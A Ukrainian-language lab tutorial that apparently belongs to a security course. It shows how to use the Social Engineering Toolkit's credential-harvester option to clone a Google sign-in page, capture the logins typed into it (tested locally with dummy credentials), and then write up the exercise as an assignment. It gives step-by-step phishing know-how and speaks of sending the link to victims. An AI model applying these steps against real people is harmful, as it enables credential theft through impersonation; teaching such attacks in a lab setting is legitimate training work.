# Підготовка Phishing Page за допомогою SET

---

> Для проведення фішингових атак на наші цілі ми можемо використовувати інструментарій соціальної інженерії (Social Engineering Toolkit — SET).
> За допомогою SET можна створювати фішингові сторінки для різноманітних вебсайтів.

---

> SET згенерує посилання відповідно до обраного варіанта. Після цього ми можемо надіслати цю URL-адресу жертві: щойно вона перейде за посиланням, перед нею відкриється легітимна вебсторінка реального сайту, яка насправді є фішинговою копиєю.
> Як тільки цільовий користувач введе свій логін та пароль, ми отримаємо ці облікові дані безпосередньо на екрані нашого термінала.

* Переконайтеся, що SEToolkit уже завантажено у вашу систему.

![socialEngineeringTitle](./socialEngineeringTitle.png)

* Насамперед оберіть варіант 1: Social Engineering Attacks (Атаки соціальної інженерії).

![socialEngineeringAttacks](./socialEngineeringAttacks.png)

* Після цього необхідно обрати варіант 2: Website Attack Vectors (Вектори атак на вебсайти).

![websiteAttackVectors](./websiteAttackVectors.png)

* Тепер ми готові до розгортання фішингової сторінки.
Переходимо до варіанта 3 — Credential Harvester Attack Method (Метод атаки зі збору облікових даних).

![credentialHarvesterAttackMethod](./credentialHarvesterAttackMethod.png)

* Оскільки ми створюємо фішингову сторінку, обираємо варіант 1: Web Templates (Вебшаблони).

![webTemplate](./webTemplate.png)

* Зазвичай IP-адреса залишається незмінною.
Проте на нашому сайті вам потрібно ввести адресу з буфера обміну та **натиснути Enter**, щоб продовжити.

```sh
set:webattack>1
[-] Credential harvester will allow you to utilize the clone capabilities within SET
[-] to harvest credentials or parameters from a website as well as place them into a report

-------------------------------------------------------------------------------
--- * IMPORTANT * READ THIS BEFORE ENTERING IN THE IP ADDRESS * IMPORTANT * ---

The way that this works is by cloning a site and looking for form fields to
rewrite. If the POST fields are not usual methods for posting forms this 
could fail. If it does, you can always save the HTML, rewrite the forms to
be standard forms and use the "IMPORT" feature. Additionally, really 
important:

If you are using an EXTERNAL IP ADDRESS, you need to place the EXTERNAL
IP address below, not your NAT address. Additionally, if you don't know
basic networking concepts, and you have a private IP address, you will
need to do port forwarding to your NAT IP address from your external IP
address. A browser doesn’t know how to communicate with a private IP
address, so if you don't specify an external IP address if you are using
this from an external perspective, it will not work. This isn't a SET issue
this is how networking works.

set:webattack> IP address for the POST back in Harvester/Tabnabbing [192.168.88.22]: 127.0.0.1
```

* Тепер інструмент соціальної інженерії створить фішингову сторінку на нашому майданчику.

* Оберіть варіант 2, щоб створити фішингову сторінку Google. Після цього сторінку буде згенеровано на нашому сайті.

![googlePage](./googlePage.png)

* Інструментарій соціальної інженерії скомпонує нашу фішингову сторінку.
SEToolkit генерує фішингову сторінку Google на нашому локальному хості (тобто на нашій IP-адресі).

![googlePhishingCreated](./googlePhishingCreated.png)

> SEToolkit створив фішингову сторінку Google на нашому ресурсі (тобто на нашій IP-адресі).

![alt text](fakedGoogleForm.png)

<br/>

> Вказуємо будь які креди та натискаємо "sign in"

![alt text](image-1.png)

> Повертаємось до терміналу з SET, бачимо наступне:

```sh
127.0.0.1 - - [09/Jun/2026 10:04:56] "GET / HTTP/1.1" 200 -
[*] WE GOT A HIT! Printing the output:
PARAM: GALX=SJLCkfgaqoM                                                                                                                                                   
PARAM: continue=https://accounts.google.com/o/oauth2/auth?zt=ChRsWFBwd2JmV1hIcDhtUFdldzBENhIfVWsxSTdNLW9MdThibW1TMFQzVUZFc1BBaURuWmlRSQ%E2%88%99APsBz4gAAAAAUy4_qD7Hbfz38w8kxnaNouLcRiD3YTjX                                                                                                                                                        
PARAM: service=lso                                                                                                                                                        
PARAM: dsh=-7381887106725792428                                                                                                                                           
PARAM: _utf8=â                                                                                                                                                            
PARAM: bgresponse=js_disabled                                                                                                                                             
PARAM: pstMsg=1                                                                                                                                                           
PARAM: dnConn=                                                                                                                                                            
PARAM: checkConnection=                                                                                                                                                   
PARAM: checkedDomains=youtube                                                                                                                                             
POSSIBLE USERNAME FIELD FOUND: Email=student                                                                                                                              
POSSIBLE PASSWORD FIELD FOUND: Passwd=123456                                                                                                                              
PARAM: signIn=Sign+in                                                                                                                                                     
PARAM: PersistentCookie=yes                                                                                                                                               
[*] WHEN YOU'RE FINISHED, HIT CONTROL-C TO GENERATE A REPORT.                                                                                                             
                                                                                                                                                                    
                                                                                                                                                                          
127.0.0.1 - - [09/Jun/2026 11:08:20] "GET / HTTP/1.1" 200 -
127.0.0.1 - - [09/Jun/2026 11:08:34] "GET / HTTP/1.1" 200 -
127.0.0.1 - - [09/Jun/2026 11:08:58] "GET / HTTP/1.1" 200 -
127.0.0.1 - - [09/Jun/2026 11:08:58] "GET /favicon.ico HTTP/1.1" 404 -
127.0.0.1 - - [09/Jun/2026 11:09:18] "GET / HTTP/1.1" 200 -

```

> Результат досягнуто: <br>

POSSIBLE USERNAME FIELD FOUND:Email=student <br>
POSSIBLE PASSWORD FIELD FOUND: Passwd=123456 <br>

---

## Завдання на самостійне опрацювання

1. Створіть аналогічне середовище та відтворіть послідовно всі кроки, що наведено в цьому гайді. 
2. Створіть звіт з текстовим поясненням своїх кроків та відповідними скріншотами.
3. Надайте посилання на звіт (GitHub або GoogleDrive) в якості відповіді.